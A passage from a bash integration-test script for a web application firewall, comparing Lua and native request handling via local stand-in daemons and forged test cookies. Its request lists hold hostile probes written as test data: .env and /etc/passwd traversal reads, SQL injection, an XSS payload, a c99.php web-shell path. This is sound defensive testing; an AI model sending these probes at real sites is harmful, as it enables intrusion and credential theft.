# difference. The site is not there, so who passes gets a 502, by cfm.lua or not.
if grep -qE '^[[:space:]]*cfm_flow[[:space:]]+front[[:space:]]+\$cfm_front;' "$R/conf/nginx.conf"; then
    fr_tok="first-steps-check-of-this-run-only-0123456789"
    printf 'return "%s"\n' "$fr_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    tab_file="$(dirname "$0")/front.bin" tab_at "$(date +%s)" "$R/lib/edge-tables.bin"
    printf '%s\n' "off.example.com off;" "on.example.com on;" "locked.example.com on;" >"$R/conf/cfm-flow.conf"
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5
    fr_st() { curl -s -m 5 -H "X-CFM-Token: $fr_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"flow":{[^}]*}' || true; }
    fr_n() { grep -oE "\"$2\":[0-9]+" <<<"$1" | cut -d: -f2 || true; }
    for _ in $(seq 30); do [ -n "$(fr_st)" ] && break; sleep 0.5; done
    # crawlers and CDNs of CFM's own list, whatever is in it today
    fr_crawler="$(grep -m1 -oE '^[0-9.]+(/[0-9]+)? 1;' "$R/conf/challenge_waf_bypass.conf" | sed 's#[/ ].*##')"
    fr_cdn="$(grep -m1 -oE '^[0-9.]+(/[0-9]+)? 2;' "$R/conf/challenge_waf_bypass.conf" | sed 's#[/ ].*##')"
    fr_all=0; fr_bad=0
    # fr_ask HOST PORT-AND-SCHEME CLIENT PATH [curl's]: the status and the headers a step of these sets
    fr_ask() {
        curl -sk -o /dev/null -D - --max-time 5 --interface 127.0.0.77 --resolve "$1:9080:127.0.0.1" --resolve "$1:9043:127.0.0.1" -H "CF-Connecting-IP: $3" "${@:5}" "$2/$4" \
            | tr -d '\r' | grep -iE '^(HTTP/|x-cfm-(action|bypass|edge-ban|ua-emergency):|cache-control:)' | sed 's/^HTTP.*\([0-9][0-9][0-9]\).*/\1/' | sort | paste -sd'|' || true
    }
    while read -r fr_who fr_path fr_more; do
        for u in http 9080 https 9043; do
            case $u in http | https) fr_s=$u; continue ;; esac
            fr_off="$(eval "fr_ask off.example.com $fr_s://off.example.com:$u '$fr_who' '$fr_path' $fr_more")"
            fr_cmp="$(eval "fr_ask cmp.example.com $fr_s://cmp.example.com:$u '$fr_who' '$fr_path' $fr_more")"
            fr_on="$(eval "fr_ask on.example.com $fr_s://on.example.com:$u '$fr_who' '$fr_path' $fr_more")"
            fr_all=$((fr_all + 1))
            # (a user agent that is blocked gets no answer at all)
            if [ "$fr_off" != "$fr_cmp" ] || [ "$fr_off" != "$fr_on" ] || { [ -z "$fr_off" ] && ! grep -qi badbot <<<"$fr_more"; }; then
                fr_bad=$((fr_bad + 1)); echo "        $fr_who /$fr_path $fr_more ($u): Lua [$fr_off] compared [$fr_cmp] cfm-edge [$fr_on]"
            fi
        done
    done <<EOF
203.0.113.10 p
203.0.113.10 .well-known/acme-challenge/x -A badbot
203.0.113.10 p -d a=1
10.9.9.9 p
10.9.9.9 p -d a=1
10.9.9.9 p?cfm_nc=1
192.168.7.7 p
203.0.113.11 p
203.0.113.11 wp-login.php -d log=a
203.0.113.11 .well-known/acme-challenge/x
203.0.113.11 .well-known/x.php
203.0.113.11 .well-known/x?a=1
203.0.113.11 .well-known/x -d a=1
203.0.113.11 .well-known/caldav -X PROPFIND
203.0.113.11 .well-known/%78
203.0.113.11 .well-known/x -H 'Upgrade: websocket'
203.0.113.11 p -A 'badbot/1.0'
203.0.113.11 p -A 'Mozilla/5.0 (compatible; BadBot/2; +http://x)'
203.0.113.11 p -A 'slowbot/1.0'
203.0.113.11 p -H 'User-Agent:'
203.0.113.11 p?cfm_nc=1
$fr_crawler p
$fr_crawler p -A badbot
$fr_cdn p
$fr_cdn .well-known/x.php
EOF
    check "first steps: cfm.lua, cfm.lua compared, and cfm-edge itself answer alike ($fr_all requests, $fr_bad differ)" test "$fr_bad" = 0 -a "$fr_all" = 50 -a -n "$fr_crawler" -a -n "$fr_cdn"
    fr_held="$(fr_ask locked.example.com http://locked.example.com:9080 "$fr_crawler" p)"
    fr_now="$(fr_st)"
    echo "  ${fr_now:-no flow}"
    check "first steps: the comparison finds no difference" test "$(fr_n "$fr_now" differ)" = 0 -a "$(fr_n "$fr_now" same)" -ge 48
    check "first steps: cfm-edge ended those that end there, and none failed" \
        test "$(fr_n "$fr_now" front_failed)" = 0 -a "$(fr_n "$fr_now" none)" = 0 -a "$(fr_n "$fr_now" bans)" = 6 -a "$(fr_n "$fr_now" passed)" -ge 16 -a "$(fr_n "$fr_now" went_on)" -ge 15 -a "$(fr_n "$fr_now" ua)" = 4
    check "first steps: a crawler of a site under lockdown is not let through ($fr_held)" test "$(fr_ask locked.example.com http://locked.example.com:9080 203.0.113.11 p)" = "$fr_held"
    rm -f "$R/conf/cfm-flow.conf" "$R/lib/lua/cfm_bridge_token.lua" "$R/lib/edge-tables.bin"
fi

# mid_check WHAT ATLEAST [TOKEN]: of all requests since the last time, cfm-edge would have sent each where cfm.lua did (cfm_middle, NATIVE-FLOW.md step 5.3)
mid_was=0
mid_check() {
    grep -qE '^[[:space:]]*cfm_middle[[:space:]]' "$R/conf/nginx.conf" || return 0
    local now same other
    sleep 0.3
    now="$(curl -s -m 5 -H "X-CFM-Token: ${3:-$ak_tok}" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"flow":{[^}]*}' || true)"
    same="$(grep -oE '"middle_same":[0-9]+' <<<"$now" | cut -d: -f2 || true)"
    other="$(grep -oE '"middle_(differ|fact|short)":[0-9]+' <<<"$now" | cut -d: -f2 | paste -sd+ - || true)"
    check "$1: cfm-edge would have sent each request where cfm.lua did ($((${same:-0} - mid_was)) of them, $other not)" \
        test "$((${same:-0} - mid_was))" -ge "$2" -a "$other" = 0+0+0
    [ "$other" = 0+0+0 ] || grep -h 'middle_differ' "$R"/logs/*.log | sed 's/.*middle_differ/        middle_differ/; s/ while .*//' | cut -c1-260 | sort | uniq -c | sort -rn | head -12
    mid_was="${same:-0}"
}

# The daemon asked (cfm_ask, NATIVE-FLOW.md step 3), through CFM's real configuration, by three hosts: cfm_decision.lua alone, compared
# with cfm-edge, and cfm-edge itself. A stand-in for the daemon answers by the path, and writes down what it was asked: the same,
# byte for byte, but for the host's name.
if grep -qE '^[[:space:]]*cfm_ask[[:space:]]' "$R/conf/nginx.conf"; then
    ak_live=/var/run/cfm/cfm_nginx.sock
    if [ -e "$ak_live" ]; then bad "the daemon asked: $ak_live is there: a live node?"; else
    ak_tok="the-daemon-asked-check-of-this-run-only-0123456789"
    printf 'return "%s"\n' "$ak_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    printf '%s\n' "off.example.com off;" "on.example.com on;" "all.example.com on;" >"$R/conf/cfm-ask.conf"
    # a fourth host has its GETs from the first step to the last by cfm-edge (step 5.4), where CFM's config has cfm_node
    ak_whole=0
    if grep -qE '^[[:space:]]*cfm_node[[:space:]]' "$R/conf/nginx.conf"; then
        ak_whole=1
        echo "all.example.com on;" >"$R/conf/cfm-middle.conf"
        ak_rows="$(printf 's %s\n' 'cookie_refresh 1' 'cookie_life 3600' 'cadence 1' 'policies 1' 'site_cache 1' 'micro_cache 1'; echo 'w on'; echo 'end 7')"
        ak_about="1 $(date +%s)"
        printf 'CFMNODE1 %s %s\n%s\n' "$ak_about" "$(printf '%s\n%s\n' "$ak_about" "$ak_rows" | openssl dgst -sha256 -r | cut -d' ' -f1)" "$ak_rows" >"$R/lib/edge-node.policy"
        chmod 0644 "$R/lib/edge-node.policy"
        # (the lists that a node always has)
        tab_file="$(dirname "$0")/front.bin" tab_at "$(date +%s)" "$R/lib/edge-tables.bin"
        wx_put 9 "end 0"
    fi
    # (and the rest of the way is compared for all of it: $cfm_middle, step 5.3)
    echo '"~." on;' >"$R/conf/cfm-flow.conf"
    mkdir -p "$R/akd/logs" "$(dirname "$ak_live")" "$R/spare"; chmod 0755 "$R/spare"
    cat >"$R/akd/nginx.conf" <<EOF
user nobody $NOBODY_GROUP;
pid $R/akd/nginx.pid;
error_log $R/akd/logs/error.log;
events {}
http {
    log_format q '\$request_uri \$http_x_cfm_token';
    log_format t escape=none '\$request_method \$request_uri \$content_type \$http_x_cfm_token \$request_body';
    access_log $R/akd/logs/q.log q;
    map \$arg_uri \$said {
        default '{"clrrv":0,"ip_action":"allow","vhost_action":"allow"}';
        "~^%2Fblock" '{"clrrv":0,"ip_action":"block","vhost_action":"allow"}';
        "~^%2Fchallenge" '{"clrrv":0,"ip_action":"allow","vhost_action":"challenge"}';
        "~^%2Frule" '{"clrrv":0,"ip_action":"allow","vhost_action":"allow","rule_action":"block","rule_id":"r1"}';
        "~^%2Fbroken" '{"ip_action":';
    }
    server {
        listen unix:$ak_live;
        listen unix:$R/spare/cfm_nginx.sock;
        location = /nginx/decision { if (\$arg_uri ~ "^%2Ferror") { return 500 "no"; } default_type application/json; return 200 \$said; }
        # what it is only told: written down when it is read
        location / { access_log $R/akd/logs/t.log t; proxy_pass http://unix:$R/spare/read.sock:; }
    }
    server { listen unix:$R/spare/read.sock; access_log off; location / { return 200 '{}'; } }
}
EOF
    "$BIN" -p "$R/akd/" -c "$R/akd/nginx.conf"
    # A client without an address, on a socket: the only one here that does not come through the trusted proxy and is not left alone
    # as this machine's. What is asked of it has its handshake.
    cp "$R/conf/nginx.conf" "$R/ak.conf"
    sed -i "0,/^        listen 9043 ssl;/s##        listen 9043 ssl;\n        listen unix:$R/spare/direct.sock ssl;#" "$R/conf/nginx.conf"
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5
    ak_st() { curl -s -m 5 -H "X-CFM-Token: $ak_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"ask":{[^}]*}' || true; }
    ak_n() { grep -oE "\"$2\":[0-9]+" <<<"$1" | cut -d: -f2 || true; }
    # each worker's Lua keeps the token before this one, or that there was none, for up to 10 s
    sleep 11
    ak_before="$(ak_st)"
    : >"$R/akd/logs/q.log"
    ak_ask() {
        curl -sk -o /dev/null -D - --max-time 5 --interface 127.0.0.77 --resolve "$1:9080:127.0.0.1" --resolve "$1:9043:127.0.0.1" -H "CF-Connecting-IP: $3" "${@:5}" "$2/$4" \
            | tr -d '\r' | grep -viE '^(date:|$)' | sed "s/^HTTP.*\([0-9][0-9][0-9]\).*/\1/; s/$1\.example/H.example/g" | sort | paste -sd'|' || true
    }
    ak_all=0; ak_bad=0; ak_lines="$(wc -l <"$R/logs/access.log")"
    while read -r ak_who ak_path ak_more; do
        for u in http 9080 https 9043; do
            case $u in http | https) ak_s=$u; continue ;; esac
            ak_got=()
            for h in off cmp on all; do ak_got+=("$(eval "ak_ask $h.example.com $ak_s://$h.example.com:$u '$ak_who' '$ak_path' $ak_more")"); done
            ak_all=$((ak_all + 1))
            if [ -z "${ak_got[0]}" ] || [ "${ak_got[0]}" != "${ak_got[1]}" ] || [ "${ak_got[0]}" != "${ak_got[2]}" ] || [ "${ak_got[0]}" != "${ak_got[3]}" ]; then
                ak_bad=$((ak_bad + 1)); echo "        $ak_who /$ak_path $ak_more ($u): Lua [${ak_got[0]}] compared [${ak_got[1]}] cfm-edge [${ak_got[2]}] all of it [${ak_got[3]}]"
            fi
        done
    done <<'EOF'
203.0.113.31 p
203.0.113.31 p
203.0.113.31 p?a=1&b=%20c&d
203.0.113.31 a%20b/%CE%B1%CE%B2.php?x='y'
203.0.113.31 %70lain
203.0.113.31 robots.txt
203.0.113.31 x/a.css.php
203.0.113.31 p -d a=1
203.0.113.31 p -X PROPFIND
203.0.113.31 p?ua=1 -A "Mozilla/5.0 (X11; (nested) é) \"q\" 100% +a"
203.0.113.31 p?ua=2 -H User-Agent:
203.0.113.31 block
203.0.113.31 challenge
203.0.113.31 rule
203.0.113.31 broken
203.0.113.31 error
94.64.9.9 p
2001:db8:5::1 p
203.0.113.31 p?cfm_nc=1&z=2
EOF
    # and the log has the same of each
    ak_log() { tail -n "+$((ak_lines + 1))" "$R/logs/access.log" | grep -aF " host=$1.example.com " | grep -aoE " (method|uri|status|up|pass|mwhy|sch|xfp_out|ucache)=(\"[^\"]*\"|[^ ]*)" | paste -sd' ' | sed 's/  method=/\n method=/g' | LC_ALL=C sort; }
    sleep 0.3; ak_log off >"$R/ak.loff"; ak_log all >"$R/ak.lall"
    check "the daemon asked: the log has the same of them, by cfm.lua and by cfm-edge from the first step to the last ($(wc -l <"$R/ak.loff") lines)" \
        bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(wc -l <"$1")" -ge 36 ]' _ "$R/ak.loff" "$R/ak.lall"
    [ "$(cat "$R/ak.loff")" = "$(cat "$R/ak.lall")" ] || LC_ALL=C sort "$R/ak.loff" "$R/ak.lall" | uniq -u | head -6 | cut -c1-600 | sed 's/^/        /'
    ak_tls=""
    for v in --http1.1 --http2 "--tls-max 1.2"; do for h in off cmp on all; do
        # shellcheck disable=SC2086
        ak_tls="$ak_tls $(curl -sk -o /dev/null -w '%{http_code}' --max-time 5 $v --unix-socket "$R/spare/direct.sock" "https://$h.example.com/direct${v//[^a-z0-9]/}" || true)"
    done; done
    # (500: there is no address to go on to; one that is refused before the question would have a 403)
    check "the daemon asked: clients that come by themselves ($ak_tls)" test "$ak_tls" = " 500 500 500 500 500 500 500 500 500 500 500 500"
    # a client that has solved a challenge: the cookie is made anew, with the same words around it, and nobody is asked
    ak_clear=()
    for h in off on all; do for u in http://$h.example.com:9080 https://$h.example.com:9043; do
        ak_exp=$(($(date +%s) + 600))
        ak_mac="$(printf '1|%s|203.0.113.36|%s.example.com|web|bm9uY2U' "$ak_exp" "$h" | openssl dgst -sha256 -hmac "$ak_tok" -r | cut -d' ' -f1)"
        ak_c="$(printf '{"v":"1","exp":%s,"ip":"203.0.113.36","host":"%s.example.com","scope":"web","nonce":"bm9uY2U","hmac":"%s"}' "$ak_exp" "$h" "$ak_mac" | base64 -w0 | tr '+/' '-_' | tr -d =)"
        ak_clear+=("$(curl -sk -o /dev/null -D - --max-time 5 --interface 127.0.0.77 --resolve "$h.example.com:9080:127.0.0.1" --resolve "$h.example.com:9043:127.0.0.1" -H "CF-Connecting-IP: 203.0.113.36" \
            -H "Cookie: a=b; cfm_clearance=$ak_c" "$u/challenge" | tr -d '\r' | grep -iE '^(HTTP/|x-cfm-|cache-control:|set-cookie:)' \
            | sed -E "s/^HTTP.*([0-9]{3}).*/\1/; s/$ak_c/THE SAME/; s/cfm_clearance=[A-Za-z0-9_-]{100,}/cfm_clearance=ANOTHER/" | tr 'A-Z' 'a-z' | sort | paste -sd'|' || true)")
    done; done
    check "the daemon asked: a client that is cleared (${ak_clear[4]} and ${ak_clear[5]})" \
        test "${ak_clear[0]}" = "${ak_clear[2]}" -a "${ak_clear[0]}" = "${ak_clear[4]}" -a "${ak_clear[1]}" = "${ak_clear[3]}" -a "${ak_clear[1]}" = "${ak_clear[5]}" \
            -a "$(grep -c 'another; path=/; max-age=3600.*allow_cookie' <<<"${ak_clear[4]}")" = 1
    [ "${ak_clear[0]}" = "${ak_clear[4]}" ] && [ "${ak_clear[1]}" = "${ak_clear[5]}" ] || printf '        %s\n' "${ak_clear[@]}"
    ak_now="$(ak_st)"
    echo "  ${ak_now:-no ask}"
    check "the daemon asked: by cfm.lua, compared, and by cfm-edge the answers do the same ($ak_all requests, $ak_bad differ)" test "$ak_bad" = 0 -a "$ak_all" = 38
    sleep 0.3
    # (how long a connection's handshake took is each one's own)
    ak_q() { grep -F "host=$1.example.com&" "$R/akd/logs/q.log" | sed -E "s/host=$1\.example/host=H.example/; s/&rtt=[0-9]+%2F-%2F-%2F-&/\&rtt=MEASURED\&/" | LC_ALL=C sort; }
    ak_q off >"$R/ak.off"; ak_q on >"$R/ak.on"
    check "the daemon asked: the same questions, with the token ($(wc -l <"$R/ak.off") by the Lua, $(wc -l <"$R/ak.on") by cfm-edge)" \
        bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(wc -l <"$1")" -ge 30 ] && [ "$(grep -c "&fp=1%7CTLSv1\.[23]%7C.*%7Ct1[23]d.*&rtt=MEASURED&" "$1")" = 3 ] && ! grep -qv " $3$" "$1"' _ "$R/ak.off" "$R/ak.on" "$ak_tok"
    # (the EL images have no diff)
    [ "$(cat "$R/ak.off")" = "$(cat "$R/ak.on")" ] || LC_ALL=C sort "$R/ak.off" "$R/ak.on" | uniq -u | head -6 | cut -c1-2000 | sed 's/^/        /'
    check "the daemon asked: the comparison finds no difference" \
        test "$(ak_n "$ak_now" differ)" = 0 -a "$(ak_n "$ak_now" failed)" = 0 -a "$(ak_n "$ak_now" same)" -ge "$(($(ak_n "$ak_before" same) + 28))"
    check "the daemon asked: answers are kept ($(ak_n "$ak_now" copies))" test "$(ak_n "$ak_now" copies)" -ge 2
    # what it is only told: refusals, hits that are logged, and a challenge's mark, by the Lua and by cfm-edge
    sleep 0.5; : >"$R/akd/logs/t.log"
    ak_told0="$(ak_n "$(ak_st)" told)"   # (a cleared client's sign of life, above)
    for h in off on; do
        # (each its own: a client's same hit is not told twice in some seconds)
        case $h in off) ak_c=203.0.113.3 ;; *) ak_c=203.0.113.4 ;; esac
        ak_ask $h.example.com http://$h.example.com:9080 ${ak_c}3 '.env' >/dev/null
        ak_ask $h.example.com http://$h.example.com:9080 ${ak_c}4 'a?q=1%20union%20select%201,2' -A 'said "é" \x' >/dev/null
        ak_ask $h.example.com http://$h.example.com:9080 ${ak_c}5 'a?q=<script>alert(1)</script>' -g >/dev/null
    done
    sleep 0.5
    # (the WAF's count of requests goes out once a minute, by the request that is there then: it is no part of this)
    ak_count=' /nginx/waf/stats '
    ak_t() { grep -avF "$ak_count" "$R/akd/logs/t.log" | grep -aF "\"$1.example.com\"" | sed -E "s/$1\.example/H.example/g; s/203\.0\.113\.[34]([345])/CLIENT\1/g" | while IFS= read -r l; do
        # (the order of an object's fields is nobody's)
        printf '%s %s\n' "${l%%\{*}" "$(tr '{},' '\n\n\n' <<<"${l#*\{}" | LC_ALL=C sort | paste -sd, -)"; done | LC_ALL=C sort; }
    ak_t off >"$R/ak.toff"; ak_t on >"$R/ak.ton"
    ak_told="$(ak_n "$(ak_st)" told)"; ak_told=$((${ak_told:-0} - ${ak_told0:-0} - $(grep -acF "$ak_count" "$R/akd/logs/t.log" || true)))
    if [ "$ak_whole" = 1 ]; then
        ak_q all >"$R/ak.all"
        check "a GET by cfm-edge from the first step to the last: the same questions ($(wc -l <"$R/ak.all"))" bash -c '[ "$(cat "$1")" = "$(cat "$2")" ]' _ "$R/ak.off" "$R/ak.all"
        [ "$(cat "$R/ak.off")" = "$(cat "$R/ak.all")" ] || LC_ALL=C sort "$R/ak.off" "$R/ak.all" | uniq -u | head -6 | cut -c1-2000 | sed 's/^/        /'
        # a GET with a body that names no length, which only HTTP/2 can send: it is not one without a body
        ak_body() { ak_n "$(curl -s -m 5 -H "X-CFM-Token: $ak_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"flow":{[^}]*}' || true)" left_body; }
        ak_b0="$(ak_body)"
        ak_b="$(printf 'x=1' | curl -sk -o /dev/null -w '%{http_version}' --http2 -X GET -T - --max-time 5 --interface 127.0.0.77 --resolve all.example.com:9043:127.0.0.1 -H 'CF-Connecting-IP: 203.0.113.37' https://all.example.com:9043/p || true)"
        check "a GET by cfm-edge from the first step to the last: one with a body of HTTP/2 is not (over $ak_b)" test "$ak_b" = 2 -a "$(ak_body)" = "$((ak_b0 + 1))"
        ak_f="$(curl -s -m 5 -H "X-CFM-Token: $ak_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"flow":{[^}]*}' || true)"
        check "a GET by cfm-edge from the first step to the last: they were cfm-edge's ($(grep -oE '"(get|left)_[a-z_]+":[1-9][0-9]*' <<<"$ak_f" | tr -d '"' | paste -sd' '))" \
            test "$(ak_n "$ak_f" get_site)" -ge 27 -a "$(ak_n "$ak_f" get_challenge)" -ge 2 -a "$(ak_n "$ak_f" get_refused)" -ge 4 -a "$(ak_n "$ak_f" get_failed)" = 0
    fi
    # (a CFM from before 5.2 tells it all by its Lua)
    ak_want=0; if grep -q cfm_ask_tell_v1 "$CFM/configs/lua/cfm_ask.lua"; then ak_want=4; fi
    check "the daemon told: the same by cfm.lua and by cfm-edge ($(wc -l <"$R/ak.toff") and $(wc -l <"$R/ak.ton"), cfm-edge itself $ak_told)" \
        bash -c '[ "$(cat "$1")" = "$(cat "$2")" ] && [ "$(wc -l <"$1")" -ge 5 ] && [ "${3:-0}" = "$4" ]' _ "$R/ak.toff" "$R/ak.ton" "$ak_told" "$ak_want"
    # it goes away: everybody passes, as by the Lua, and nobody waits long
    "$BIN" -p "$R/akd/" -c "$R/akd/nginx.conf" -s stop; sleep 0.5; rm -f "$ak_live" "$R/spare/cfm_nginx.sock"
    ak_gone=""; for i in 1 2 3 4 5; do ak_gone="$ak_gone $(ak_ask on.example.com http://on.example.com:9080 203.0.113.32 "gone$i")"; done
    ak_lua="$(ak_ask off.example.com http://off.example.com:9080 203.0.113.32 gone)"
    ak_now="$(ak_st)"
    ak_con="$(ak_n "$ak_now" connect)"; ak_left="$(ak_n "$ak_now" left_alone)"
    # (3 and 2; more by two at the most where the WAF's count of requests, two messages, goes out just then)
    check "the daemon asked: it is away, and is left alone after three ($ak_gone, $ak_con tried, $ak_left not)" \
        test "$ak_gone" = " $ak_lua $ak_lua $ak_lua $ak_lua $ak_lua" -a "${ak_con:-0}" -ge 3 -a "${ak_left:-0}" -ge 2 -a "$((${ak_con:-0} + ${ak_left:-0}))" -le 7
    mid_check "the daemon asked" 100
    cp "$R/ak.conf" "$R/conf/nginx.conf"
    rm -f "$R/conf/cfm-middle.conf" "$R/lib/edge-node.policy" "$R/lib/edge-tables.bin" "$R/lib/waf-excludes.policy" "$R/conf/cfm-flow.conf" "$R/conf/cfm-ask.conf" "$R/lib/lua/cfm_bridge_token.lua"
    fi
fi

# The WAF's hits (NATIVE-FLOW.md step 5.5), through CFM's real configuration, rules and Lua: every request by four hosts, cfm.lua alone (off), cfm.lua with what cfm-edge would have
# done held against it (cmp, on), and cfm-edge itself (all). Each host has clients of its own, for one client is told of once in a while. The answers with all
# their headers, the lines in both logs and what the daemon hears have to be the same.
if [ -f "$CFM/configs/lua/cfm_waf_native_request.lua" ] && grep -q cfm_waf_push_forget_v1 "$CFM/configs/lua/cfm_waf_native_request.lua"; then
    ht_live=/var/run/cfm/cfm_nginx.sock
    if [ -e "$ht_live" ]; then bad "the WAF's hits: $ht_live is there: a live node?"; else
    ht_tok="the-hits-of-the-waf-check-of-this-run-only-0123456789"
    printf 'return "%s"\n' "$ht_tok" >"$R/lib/lua/cfm_bridge_token.lua"; chmod a+r "$R/lib/lua/cfm_bridge_token.lua"
    printf '%s\n' "off.example.com off;" "cmp.example.com compare;" "on.example.com on;" "all.example.com all;" >"$R/conf/cfm-middle.conf"
    echo '"~." on;' >"$R/conf/cfm-flow.conf"; echo '"~." on;' >"$R/conf/cfm-ask.conf"
    ht_rows="$(printf 's %s\n' 'cookie_refresh 1' 'cookie_life 3600' 'cadence 1' 'policies 1' 'site_cache 1' 'micro_cache 1'; echo 'w on'; echo 'end 7')"
    ht_about="1 $(date +%s)"
    printf 'CFMNODE1 %s %s\n%s\n' "$ht_about" "$(printf '%s\n%s\n' "$ht_about" "$ht_rows" | openssl dgst -sha256 -r | cut -d' ' -f1)" "$ht_rows" >"$R/lib/edge-node.policy"
    chmod 0644 "$R/lib/edge-node.policy"
    tab_file="$(dirname "$0")/front.bin" tab_at "$(date +%s)" "$R/lib/edge-tables.bin"
    # below /own/ the site sets what three rules do
    wx_put 11 "$(printf 'e path block 0 1 0 0 0 /own/\nr 302\ne path challenge_v2 0 1 0 0 0 /own/\nr 530\ne path logonly 0 1 0 0 0 /own/\nr 104\nend 3')"
    cp "$R/conf/trusted_proxies.conf" "$R/ht.trusted"
    # (the lines of a hit are at info)
    cp "$R/conf/nginx.conf" "$R/ht.conf"; sed -i -E '0,/^error_log /s/^(error_log +[^ ;]+)[^;]*;/\1 info;/' "$R/conf/nginx.conf"
    # (nothing but loopback can connect here, which the WAF leaves alone, so every client comes as through a trusted proxy. With X-Test-Direct what the realip module remembers of
    # the peer goes, `r->ctx`, the third word of a request: one that came by itself, with a handshake of its own)
    cat >>"$R/conf/trusted_proxies.conf" <<'EOF'
rewrite_by_lua_block {
    if ngx.var.http_x_test_direct then
        local ffi = require "ffi"
        pcall(ffi.cdef, "typedef struct { size_t ctx_index; } cfm_test_realip_t; extern cfm_test_realip_t ngx_http_realip_module;")
        ffi.cast("void ***", require("resty.core.base").get_request())[2][ffi.C.ngx_http_realip_module.ctx_index] = nil
    end
}
EOF
    mkdir -p "$R/htd/logs" "$(dirname "$ht_live")" "$R/spare"; chmod 0755 "$R/spare"
    cat >"$R/htd/nginx.conf" <<EOF
user nobody $NOBODY_GROUP;
pid $R/htd/nginx.pid;
error_log $R/htd/logs/error.log;
events {}
http {
    log_format t escape=none '\$request_method \$request_uri \$content_type \$http_x_cfm_token \$request_body';
    access_log off;
    map \$arg_uri \$said {
        default '{"clrrv":0,"ip_action":"allow","vhost_action":"allow"}';
        "~^%2Fblock" '{"clrrv":0,"ip_action":"block","vhost_action":"allow"}';
        "~^%2Fchallenge" '{"clrrv":0,"ip_action":"allow","vhost_action":"challenge"}';
    }
    server {
        listen unix:$ht_live;
        listen unix:$R/spare/cfm_nginx.sock;
        location = /nginx/decision { default_type application/json; return 200 \$said; }
        location / { access_log $R/htd/logs/t.log t; proxy_pass http://unix:$R/spare/read.sock:; }
    }
    server { listen unix:$R/spare/read.sock; access_log off; location / { return 200 '{}'; } }
    server {
        listen 127.0.0.1:80;
        listen 127.0.0.1:443 ssl;
        ssl_certificate $R/lib/certs/selfsigned/fullchain.pem;
        ssl_certificate_key $R/lib/certs/selfsigned/privkey.pem;
        location / { return 200 "the site\n"; }
    }
}
EOF
    if "$BIN" -p "$R/htd/" -c "$R/htd/nginx.conf" 2>"$R/htd/start.log"; then
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 1.5
    # each worker's Lua keeps the token before this one for up to 10 s, and says what the node sets at its first request
    sleep 11
    for _ in $(seq 1 24); do curl -s -o /dev/null --max-time 5 --interface 127.0.0.77 -H 'CF-Connecting-IP: 203.0.113.250' -H 'Host: off.example.com' http://127.0.0.1:9080/ & done; wait
    ht_flow() { curl -s -m 5 -H "X-CFM-Token: $ht_tok" http://127.0.0.1:9080/cfm-admin/native-stats | grep -o '"flow":{[^}]*}' || true; }
    ht_n() { grep -oE "\"$2\":[0-9]+" <<<"$1" | cut -d: -f2 || true; }
    ht_cookie() {   # <host> <client>
        local exp mac; exp=$(($(date +%s) + 600))
        mac="$(printf '1|%s|%s|%s|web|bm9uY2U' "$exp" "$2" "$1" | openssl dgst -sha256 -hmac "$ht_tok" -r | cut -d' ' -f1)"
        printf '{"v":"1","exp":%s,"ip":"%s","host":"%s","scope":"web","nonce":"bm9uY2U","hmac":"%s"}' "$exp" "$2" "$1" "$mac" | base64 -w0 | tr '+/' '-_' | tr -d =
    }
    ht_0="$(ht_flow)"; : >"$R/htd/logs/t.log"
    ht_lines="$(wc -l <"$R/logs/access.log")"; ht_errs="$(wc -l <"$R/logs/error.log")"
    # (from .100 on: none of them is in front.bin's lists)
    ht_i=99; : >"$R/ht.off"; : >"$R/ht.cmp"; : >"$R/ht.on"; : >"$R/ht.all"
    while read -r ht_path ht_more; do
        for ht_who in proxied direct; do for ht_solved in no yes; do
            ht_i=$((ht_i + 1)); ht_u=https:9043; [ $((ht_i % 5)) != 0 ] || ht_u=http:9080
            for h in off cmp on all; do (
                case $h in off) ht_net=203.0.113 ;; cmp) ht_net=198.51.100 ;; on) ht_net=192.0.2 ;; all) ht_net=198.18.0 ;; esac
                ht_arg=(-H "CF-Connecting-IP: $ht_net.$ht_i"); ht_c=-
                [ "$ht_who" = proxied ] || ht_arg+=(-H 'X-Test-Direct: 1')
                if [ "$ht_solved" = yes ]; then ht_c="$(ht_cookie "$h.example.com" "$ht_net.$ht_i")"; ht_arg+=(-H "Cookie: a=b; cfm_clearance=$ht_c"); fi
                eval "curl -sk -i --path-as-is -g --max-time 5 --interface 127.0.0.77 --resolve $h.example.com:${ht_u#*:}:127.0.0.1 \"\${ht_arg[@]}\" $ht_more '${ht_u%:*}://$h.example.com:${ht_u#*:}$ht_path'" 2>/dev/null \
                    | tr -d '\r' | grep -aviE '^(date:|$)' | sed -E "s/cfm_clearance=[A-Za-z0-9_-]{100,}/cfm_clearance=ANOTHER/; s/$h\.example/H.example/g" | LC_ALL=C sort | paste -sd'|' \
                    | sed "s#^#$ht_i $ht_who $ht_solved $ht_path: #" >"$R/ht.$h.$ht_i" || true
            ) & done; wait
            for h in off cmp on all; do cat "$R/ht.$h.$ht_i" >>"$R/ht.$h"; rm -f "$R/ht.$h.$ht_i"; done
        done; done
    done <<'EOF'
/.env
/a?q=1%20union%20select%201,2 -A 'said "é" \x' -H 'Referer: https://r.example/a/b'
/a?q=<script>alert(1)</script>
/a?f=../../../../etc/passwd -H 'Referer;' -H 'Accept-Language: el'
/c99.php -A curl/8 -H 'Content-Type;'
/shop/?add-to-cart=7&b=%20x -A 'x/1 (compatible; sleepbot/1.1)'
//evil.example/?add-to-cart=7 -A 'x/1 (compatible; sleepbot/1.1)'
/shop/?add-to-cart=7 -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36'
/shop/?add_to_wishlist=7 -A 'x/1 (compatible; sleepbot/1.1)'
